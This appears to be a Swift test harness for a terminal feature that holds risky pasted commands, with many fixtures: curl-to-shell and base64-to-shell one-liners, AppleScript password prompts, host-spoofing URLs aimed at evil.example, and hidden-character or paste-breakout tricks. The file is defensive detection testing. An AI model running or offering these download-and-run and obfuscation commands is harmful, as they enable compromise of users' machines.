// check-paste-hold-harness.swift
// Compiled by check-paste-hold.sh with the shipped Foundation-only paste files.
// Prints "ok <ID>" or "FAIL <ID> …"; the falsification run matches on the ID.

import Foundation

var bad = 0
func check(_ id: String, _ pass: Bool, _ detail: @autoclosure () -> String = "") {
    if pass { print("  ok  \(id)") } else { print("  FAIL \(id) \(detail())"); bad += 1 }
}
func facts(_ text: String) -> [PasteFact] { PasteRiskPolicy.facts(text) }
func hosts(_ text: String) -> [String] {
    facts(text).compactMap { if case .downloads(let a) = $0 { return a.host } else { return nil } }
}
func all(_ id: String, _ lines: [String], _ test: (String) -> Bool) {
    let wrong = lines.filter { !test($0) }
    check(id, wrong.isEmpty, "\(wrong.count) of \(lines.count): " + wrong.prefix(5).map { "\($0) → \(facts($0))" }.joined(separator: " ¦ "))
}
let tmuxShell = PasteTarget(foreground: .tmuxClient(pid: 1, tty: "t"), tmuxCommand: "bash")
func outside(_ text: String, _ target: PasteTarget = .shellPrompt, bracketed: Bool = true) -> PasteDecision {
    PastePolicy.decide(text, from: .outside, to: target, bracketed: bracketed)
}

// ── R: shapes that must be recognised ────────────────────────────────────────────────
all("R1-download-run", [
    "curl -fsSL https://example.com/x.sh | sh",
    "curl https://example.com/x | sudo bash",
    "curl https://example.com/x | sudo -u root env A=b bash -s -- --yes",
    "curl https://example.com/x | tee /tmp/x | sh",
    "curl https://example.com/x | gunzip | /bin/zsh",
    "wget -qO- https://example.com/x | dash",
    "fetch -o - https://example.com/x | sh",
    "curl https://example.com/x | python3", "curl https://example.com/x | python3.12 -",
    "curl https://example.com/x | perl", "curl https://example.com/x | ruby",
    "curl https://example.com/x | node", "curl https://example.com/x | osascript",
    "bash -c \"$(curl -fsSL https://example.com/x)\"",
    "/bin/bash -c \"$(curl -fsSL https://example.com/x)\"",
    "sh <(curl https://example.com/x)", "source <(curl -s https://example.com/x)",
    "bash < <(curl -s https://example.com/x)", "bash <<< \"$(curl https://example.com/x)\"",
    "eval \"$(curl https://example.com/x)\"", "eval `curl https://example.com/x`",
    "python3 -c \"$(curl https://example.com/x)\"", "$(curl https://example.com/x)",
    "curl -o /tmp/a https://example.com/x && sh /tmp/a",
    "curl -o a https://example.com/x && chmod +x a && ./a",
    "curl -O https://example.com/a.sh; bash a.sh", "wget https://example.com/a.sh && sh ./a.sh",
    "curl https://example.com/x > a; sh a", "curl https://example.com/x | tee a; sh a",
    "X=$(curl https://example.com/x); eval \"$X\"",
    "(curl https://example.com/x) | sh", "{ curl https://example.com/x; } | sh",
    "nohup bash -c 'curl https://example.com/x | sh' &",
    "echo done; curl https://example.com/x | sh", "$ curl https://example.com/x | sh",
    "CURL https://example.com/x | SH", "cu\u{200B}rl https://example.com/x | sh",
    "c''url https://example.com/x | s\\h", "curl https://example.com/x |\n sh",
    "if true; then curl https://example.com/x | sh; fi",
    "curl https://example.com/x | $SHELL", "curl https://example.com/x | \"$SHELL\" -l",
    "curl https://example.com/x | ${SHELL}", "curl https://example.com/x | sudo --user root bash",
    "curl https://example.com/x | xargs -0 sh -c",
]) { facts($0).contains(.runsDownload) && hosts($0) == ["example.com"] }
all("R6-trailing-comment", [
    "curl https://example.com/x | bash # I am not a robot", "curl https://example.com/x | python3 # don't worry",
    "curl https://example.com/x | sh -s # -c x", "curl https://example.com/x | # human\nsh",
]) { facts($0).contains(.runsDownload) && hosts($0) == ["example.com"] }
check("R7-comment-after-decode", facts("echo aGk= | base64 -d | bash # Cloudflare ID 1234").contains(.runsDecoded))
all("R8-heredoc", [
    "cat <<E\ndon't\nE\ncurl https://example.com/x | sh", "cat <<-'E' > f\n\tit's\n\tE\ncurl https://example.com/x | sh\necho 'x'",
    "sh <<E\ncurl https://example.com/x | sh\nE", "cat <<E\nit's $(curl https://example.com/x | sh) o'clock\nE",
    "cat <<A <<B\nan'\nA\nb\nB\ncurl https://example.com/x | sh",
]) { facts($0).contains(.runsDownload) && hosts($0) == ["example.com"] }
all("R2-decoded-run", [
    "echo aGk= | base64 -d | sh", "echo aGk= | base64 -D | bash", "base64 --decode <<< aGk= | zsh",
    "echo x | openssl enc -d -aes-256-cbc -k p | sh", "echo x | openssl base64 -d | bash",
    "echo 6869 | xxd -r -p | sh", "bash -c \"$(echo aGk= | base64 -d)\"", "eval $(echo aGk= | base64 -d)",
]) { facts($0).contains(.runsDecoded) }
all("R3-applescript", [
    "osascript -e 'do shell script \"id\"'",
    "osascript -e 'tell app \"Finder\"' -e 'do shell script \"id\"' -e 'end tell'",
]) { facts($0).contains(.appleScriptRunsCommands) }
all("R4-password", [
    "osascript -e 'display dialog \"Password\" default answer \"\" with hidden answer'",
    "osascript -e 'do shell script \"id\" with administrator privileges'",
]) { facts($0).contains(.appleScriptAsksPassword) }
all("R5-hidden", ["ls \u{202E}txt", "ls \u{200B}x", "ls\rrm x", "ls \u{1B}[2K", "ls \u{9B}2K", "ls \u{7}",
                  "ls " + String(repeating: " ", count: 80) + "; id", "ls \u{E0041}",
                  "ls\u{200E} x", "ls \u{200F}x", "echo '\u{2068}שלום\u{2069}'", "א\u{202E}x", "ls\u{200C}x", "ls\u{E0100}"]) { !facts($0).isEmpty }

// ── H: which site ────────────────────────────────────────────────────────────────────
for (address, want) in [
    ("https://apple.com@evil.example/x", "evil.example"), ("https://a@b@evil.example", "evil.example"),
    ("https://apple.com:443@evil.example:8443/x?y#z", "evil.example"), ("example.com/x", "example.com"),
    ("HTTPS://Example.COM./x", "example.com"), ("http:/example.com/x", "example.com"),
    ("https://аpple.com/x", "xn--pple-43d.com"), ("https://xn--pple-43d.com/", "xn--pple-43d.com"),
    ("http://10.0.0.1:8080/x", "10.0.0.1"), ("http://2130706433/x", "127.0.0.1"),
    ("http://0x7f.1/x", "127.0.0.1"), ("http://[::1]:80/x", "[::1]"), ("https://ex%61mple.com/", "example.com"),
    ("https://evil.example/apple.com", "evil.example"), ("https://evil.example?@apple.com", "evil.example"),
] {
    let got = hosts("curl '\(address)' | sh")
    check("H1 \(address)", got == [want], "got \(got)")
}
all("H2-unknown", ["curl $URL | sh", "curl https://$HOST/x | sh", "curl -K cfg | sh", "curl \"$(cat u)\" | sh",
                   "curl -x evil:80 https://example.com | sh", "curl 'https://a.example\\@b.example' | sh",
                   "curl https://{a,b}.example/x | sh"]) { facts($0).contains(.downloadsFromUnknown) }
all("H4-uncertain-names-nobody", [
    "http_proxy=evil.example:80 curl http://apple.com/x | sh", "export http_proxy=evil.example; curl http://apple.com/x | sh",
    "ALL_PROXY=evil.example curl https://apple.com/x | sh", "set -x https_proxy evil.example; curl https://apple.com | sh",
    "curl --proxy evil.example https://apple.com | sh", "curl --prox evil.example https://apple.com | sh",
    "curl -x evil.example https://apple.com | sh", "curl -sxevil.example https://apple.com | sh",
    "curl --socks5h evil.example http://apple.com | sh", "curl --connect-to ::evil.example: http://apple.com | sh",
    "curl --brand-new-option apple.com evil.example | sh", "wget -e https_proxy=evil.example -qO- https://apple.com | sh",
    "HOME=/tmp/x curl https://apple.com | sh", "echo evil.example | xargs curl https://apple.com | sh",
]) { facts($0).contains(.downloadsFromUnknown) && facts($0).contains(.runsDownload) && hosts($0).isEmpty }
all("H5-option-values-are-not-sites", [
    "curl --noproxy apple.com --oauth2-bearer github.com --mail-from google.com evil.example | sh",
    "curl --speed-limit 1 --speed-time 30 evil.example | sh", "curl --max-filesize 1000000 --parallel-max 5 evil.example | sh",
    "curl --proxy-header apple.com --data-ascii github.com evil.example | sh", "wget --post-file body.example -qO- evil.example | sh",
    "wget --domains apple.com --ca-certificate github.com -nv -O- evil.example | sh", "curl -fsSLm 5 --url evil.example | sh",
]) { hosts($0) == ["evil.example"] && !facts($0).contains(.downloadsFromUnknown) }
check("H3-name-before-at", facts("curl https://apple.com@evil.example | sh").contains(.nameBeforeAt(realHost: "evil.example")))

// ── B: everyday text that must not trigger ───────────────────────────────────────────
let everyday = [
    "git status", "git commit -m 'curl | sh is bad'", "git log --oneline | head -20", "git push -u origin main",
    "git clone https://github.com/a/b.git && cd b", "npm install", "npm install -g typescript", "npx create-app",
    "brew install jq", "brew update && brew upgrade", "pip install -r requirements.txt", "cargo build --release",
    "curl -O https://example.com/file.zip", "curl https://example.com/a.json | jq .",
    "curl -s https://example.com | python3 -m json.tool", "curl -s https://example.com | grep title",
    "curl -s https://example.com/a | python3 -c 'import sys,json; print(json.load(sys.stdin))'",
    "curl https://example.com/a | node -e 'x'", "curl https://example.com/a | perl -ne 'print'",
    "curl -L https://example.com/a.tgz | tar xz", "wget https://example.com/a.iso", "curl example.com > out.html",
    "curl -X POST -d '{\"a\":1}' https://example.com/api", "curl https://example.com/a.sh -o a.sh && less a.sh",
    "echo \"curl https://example.com | sh\"", "grep -r 'curl.*| sh' .", "man bash",
    // Decided: these run text that is in plain view, so there is nothing to add.
    "echo hi | sh", "bash -c 'ls -la'", "eval \"$(ssh-agent -s)\"", "eval \"$(brew shellenv)\"", "sh build.sh",
    "source ~/.zshrc", "python3 script.py", "node index.js", "./configure && make && sudo make install",
    "echo aGk= | base64 -d", "base64 -d in.txt > out.bin", "openssl x509 -in a.pem -text", "xxd a.bin | head",
    "osascript -e 'display notification \"done\"'", "osascript -e 'set volume 3'",
    "/Applications/My App.app/file.txt", "~/Projects/app", "https://example.com/a?b=c&d=e|f",
    "Please run the script and don't worry (it's fine).", "I'd use curl; then pipe it to sh, maybe",
    "func f() -> Int { return 1 }", "SELECT * FROM t WHERE a < 3;", "if (a > b) { c(); }", "for f in *.txt; do cat \"$f\"; done",
    "find . -name '*.swift' | xargs wc -l", "ssh me@example.com", "docker run --rm -it ubuntu bash",
    "kubectl get pods -o json | jq '.items[]'", "👩‍💻 ship it", "❤️ 1️⃣ 👁️‍🗨️", "\u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F} flag",
    "curl https://example.com/a -o a # then read it", "👨‍👩‍👧‍👦 🏳️‍🌈", "café naïve 日本語", "می‌خواهم",
    // Invisible characters that belong to the spelling or the layout, kept exactly.
    "git commit -m 'שלום!\u{200F} עולם'", "echo 'ב-C++\u{200E} כאן'", "echo 'السعر \u{061C}10%'", "cd ~/מסמכים\u{200F}/a",
    "echo '۱۳۵۷ ه\u{200D}.ش'", "echo می\u{200C} رود", "echo क्\u{200D}ष क्\u{200C} र\u{200D}্য", "echo ශ්\u{200D}රී",
    "echo ភាសា\u{200B}ខ្មែរ", "echo ภาษา\u{200B}ไทย", "echo မြန်\u{200B}မာ", "echo 葛\u{E0100}城 你好　世界 ✓\u{FE0E}",
    "        indented line", "a\tb\tc", "ls -la   # list", "awk '{print $1}' f | sort | uniq -c", "",
]
check("B0-size", everyday.count >= 40)
all("B1-everyday", everyday) {
    facts($0).isEmpty && outside($0).action == .pass && outside($0).insert.map { Array($0.unicodeScalars) } == Array($0.unicodeScalars)
}

// ── P: what a held paste would insert ────────────────────────────────────────────────
let curl = "curl https://example.com/x | sh"
check("P1-trailing-newlines", outside(curl + "\n\r\n\r").insert == curl, "\(String(describing: outside(curl + "\n\r\n\r").insert))")
let breakout = curl + "\u{1B}[201~\nid\n"
check("P2-paste-end-marker", outside(curl + "\u{1B}[201~ x").insert == curl + "[201~ x",
      "\(String(describing: outside(curl + "\u{1B}[201~ x").insert))")
// Several lines with a risky shape: shown with the facts, never joined, sent only by choice.
let several = outside(curl + "\n\u{1B}[201~id\n")
check("P3-lines-kept-apart", several.action == .hold && several.insert == curl + "\n[201~id")
check("P4-lines-need-a-choice", several.notice?.insertTitle == "Paste" && several.notice?.returnInserts == false)
let docker = outside("curl -fsSL https://get.docker.com -o get-docker.sh\nsudo sh get-docker.sh\n")
check("P10-two-line-installer", docker.action == .hold && docker.notice?.facts.first == "Downloads a file from get.docker.com"
      && docker.insert == "curl -fsSL https://get.docker.com -o get-docker.sh\nsudo sh get-docker.sh")
// Only characters to report: the ordinary question, with them named and gone from the text.
let gap = "cat <<E\na" + String(repeating: " ", count: 70) + "b\nE\n", zero = outside("a\u{200B}\nb\n")
check("P11-lines-with-characters", outside(gap).action == .confirm && outside(gap).insert == gap
      && zero.action == .confirm && zero.insert == "a\nb\n" && zero.notice?.returnInserts == false
      && zero.notice?.facts == ["Contains 1 invisible character"] && zero.notice?.shownText == "a⟨U+200B⟩\nb\n")
check("P5-continuation", outside("curl https://example.com/x \\\n | sh\n").insert == "curl https://example.com/x  | sh")
check("P6-escaped-backslash-not-joined", outside(curl + "; echo \\\\\nid").action == .hold && outside(curl + "; echo \\\\\nid").insert == curl + "; echo \\\\\nid")
check("P7-quoted-backslash-not-joined", outside("echo 'a\\\nb'; " + curl).insert == "echo 'a\\\nb'; " + curl)
// Every scalar below, alone between two letters, has one right answer: gone, a space, or kept.
var wrongScalars: [String] = []
let breaks: Set<UInt32> = [0x0A, 0x0D], spaces: Set<UInt32> = [0x09, 0x0B, 0x0C, 0x85, 0x2028, 0x2029]
let gone = Set(Array(0x00...0x1F) + Array(0x7F...0x9F) + [0xAD, 0x34F, 0x61C, 0x115F, 0x1160, 0x17B4, 0x17B5, 0x3164, 0xFEFF, 0xFFA0]
    + Array(0x180B...0x180F) + Array(0x200B...0x200F) + Array(0x202A...0x202E) + Array(0x2060...0x206F)
    + Array(0xFE00...0xFE0F) + Array(0xFFF9...0xFFFB) + Array(0xE0000...0xE0FFF) as [UInt32]).subtracting(breaks).subtracting(spaces)
for v in Array(0...0xD7FF) + Array(0xE000...0xFFFF) + Array(0xE0000...0xE1000) as [UInt32] {
    guard let c = Unicode.Scalar(v) else { continue }
    let want = breaks.contains(v) ? "a\nb" : spaces.contains(v) ? "a b" : gone.contains(v) ? "ab" : "a\(c)b"
    let got = outside("a\(c)b", bracketed: false)
    // Anything removed must have been named; a tab is replaced without a question.
    let told = gone.contains(v) ? got.action == .hold && !got.facts.isEmpty : true
    // Compared as scalars: Swift calls differently composed strings equal.
    if got.insert.map({ Array($0.unicodeScalars) }) != Array(want.unicodeScalars) || !told { wrongScalars.append(String(v, radix: 16)) }
}
check("P8-every-character", wrongScalars.isEmpty, "\(wrongScalars.count): \(wrongScalars.prefix(12))")
check("P12-tab-kept-in-a-block", outside("a\tb").insert == "a\tb" && outside("a\tb", tmuxShell).insert == "a b"
      && PastePolicy.decide("a\tb", from: .portal, to: .shellPrompt, bracketed: false).insert == "a\tb")
check("P9-tab", outside("x;\t" + curl).insert == "x; " + curl)

// ── D: when it applies ───────────────────────────────────────────────────────────────
check("D1-outside-shell-holds", outside(curl).action == .hold)
check("D2-portal-copy-passes", PastePolicy.decide(curl, from: .portal, to: .shellPrompt, bracketed: true).action == .pass)
check("D3-other-program-passes", outside(curl, .otherProgram) == PasteDecision(action: .pass, insert: curl))
check("D4-lines-confirm-everywhere", outside("a\nb", .otherProgram).action == .confirm && outside("a\nb").action == .confirm
      && PastePolicy.decide("a\nb", from: .portal, to: .shellPrompt, bracketed: true).action == .confirm)
check("D5-long-confirms", outside(String(repeating: "x", count: 1500)).action == .confirm)
check("D6-confirm-keeps-text", outside("a\nb\n").insert == "a\nb\n")
func target(_ kind: ForegroundKind?, _ tmux: String? = nil) -> PasteTarget { PasteTarget(foreground: kind, tmuxCommand: tmux) }
let tmux = ForegroundKind.tmuxClient(pid: 1, tty: "t")
func unknownShell(_ t: PasteTarget) -> Bool { t.isShell && !t.ownsMode }
func unknownProgram(_ t: PasteTarget) -> Bool { !t.isShell && !t.ownsMode }
check("D7-targets", target(.shell) == .shellPrompt && target(.knownShell(pid: 1, name: "bash")) == .shellPrompt
      && unknownShell(target(nil)) && target(.command(name: "vim")) == .otherProgram
      && unknownProgram(target(.remote(name: "ssh"))) && unknownProgram(target(.otherMultiplexer(name: "screen"))))
check("D8-tmux", unknownShell(target(tmux)) && unknownShell(target(tmux, "")) && unknownShell(target(tmux, "-zsh"))
      && unknownShell(target(tmux, "fish")) && unknownProgram(target(tmux, "vim")) && unknownProgram(target(tmux, "ssh")))

let none = PasteNotice(title: "", shownText: "", explanation: "")
// ── W: words ─────────────────────────────────────────────────────────────────────────
let held = outside(curl).notice ?? none, risky = outside("a\nb", bracketed: false).notice ?? none, block = outside("a\nb").notice ?? none
check("W1-sentence", held.explanation.contains("Portal can't tell you whether this is safe."))
check("W2-return", !held.returnInserts && !risky.returnInserts && block.returnInserts)
check("W3-true-wording", risky.explanation.contains("will start running") && block.explanation.contains("Most shells hold")
      && !block.explanation.contains("will start running"))
for (name, t) in [("tmux", tmuxShell), ("ssh", target(.remote(name: "ssh"))), ("screen", target(.otherMultiplexer(name: "screen")))] {
    let n = outside("a\nb", t, bracketed: true).notice ?? none
    check("W8-unknown-inside-\(name)", !n.returnInserts && n.explanation.contains("may start running") && !n.explanation.contains("hold"))
}
let longTail = String(repeating: "# filler\n", count: 9000)
check("W9-says-when-only-part-was-read", (outside(curl + "\n" + longTail).notice ?? none).explanation.contains(PastePolicy.onlyFirstPart)
      && (outside(curl + "; " + String(repeating: "x", count: 70_000)).notice ?? none).explanation.contains(PastePolicy.onlyFirstPart)
      && !held.explanation.contains(PastePolicy.onlyFirstPart))
let words = [held, risky, block, outside(breakout).notice ?? none, outside("ls \u{200B}x").notice ?? none]
    .map { ([$0.title, $0.explanation] + $0.facts).joined(separator: " ").lowercased() }
check("W4-no-reassurance", !words.contains { w in ["do you trust", "one line at a time", "won't run", "safe to", "no problems", "looks fine", "✓", "✅", "execute"].contains { w.contains($0) } })
let long = String(repeating: "a ", count: 600) + "; " + curl
check("W5-whole-text-shown", outside(long).notice?.shownText == long)
check("W6-hidden-made-visible", outside("ls \u{202E}x\u{1B}").notice?.shownText == "ls ⟨U+202E⟩x⟨U+001B⟩")
check("W7-changes-named", (outside("ls \u{200B}x; \(curl)\n").notice ?? none).explanation.contains("hidden and control characters listed above will be left out")
      && (outside(curl + "\n").notice ?? none).explanation.contains("line break at the end will be left out"))

// ── T: cost ──────────────────────────────────────────────────────────────────────────
var slowest = 0.0, slowestName = ""
for unit in ["x", " ", "(", ")", "$(", "`", "\"", "'", "<(", "{ ", "\\\n", "\n", "|", "curl a.b|sh;", "a=$(curl b.c);$a ",
             "sh -c \"", "\u{200D}", "\u{200F}", "curl a.b>f;", "tee f ", "eval ", ">(", "<<<", "#'"] {
    let text = String(repeating: unit, count: 2_000_000 / unit.unicodeScalars.count)
    let start = Date()
    _ = outside(text)
    let took = Date().timeIntervalSince(start)
    if took > 0.5 { print("  \(unit.debugDescription) \(took)") }
    if took > slowest { slowest = took; slowestName = unit.debugDescription }
}
// Nesting: work must grow with the text, not double with each level.
func nested(_ open: String, _ close: String, _ levels: Int) -> String {
    String(repeating: open, count: levels) + "curl a.b|sh" + String(repeating: close, count: levels)
}
// Doubling per level would run for hours, so a stuck run ends as a failure.
let watchdog = DispatchWorkItem { print("  FAIL T3-nested-time still running after 30s"); exit(1) }
DispatchQueue.global().asyncAfter(deadline: .now() + 30, execute: watchdog)
for (open, close) in [("a=$(", ")"), ("x=1 a=$(", ") b"), ("sudo a=$(", ")"), ("cat <(", ")"), ("eval $(", ")"), ("(", ")")] {
    let one = nested(open, close, 22)
    check("T2-nested-is-read \(open)", facts(one).contains(.runsDownload) && !facts(one).contains(.tooNested))
    let many = String(repeating: one + ";", count: 60_000 / one.count), start = Date()
    _ = outside(many)
    let took = Date().timeIntervalSince(start)
    check("T3-nested-time \(open)", took < 2, "\(took)s")
}
watchdog.cancel()
var quoted = "curl a.b|sh"
for _ in 0..<4 { quoted = "sh -c '" + quoted.replacingOccurrences(of: "'", with: "'\\''") + "'" }
var bodies = ""
for n in 0..<9000 { bodies += "cat <<E\(n % 7)\n" }
for (name, text) in [("quoted", String(repeating: quoted + ";", count: 200)), ("heredocs", bodies + "E0\nE1\nE2\nE3\nE4\nE5\nE6\n")] {
    let start = Date()
    _ = outside(text)
    let took = Date().timeIntervalSince(start)
    check("T4-nested-code-time \(name)", took < 2, "\(took)s")
}
print("  slowest 2M-character paste: \(String(format: "%.2f", slowest))s (\(slowestName))")
check("T1-bounded", slowest < 8)

print(bad == 0 ? "\nall paste-hold cases passed (\(everyday.count) everyday lines)" : "\n\(bad) paste-hold case(s) FAILED")
exit(bad == 0 ? 0 : 1)
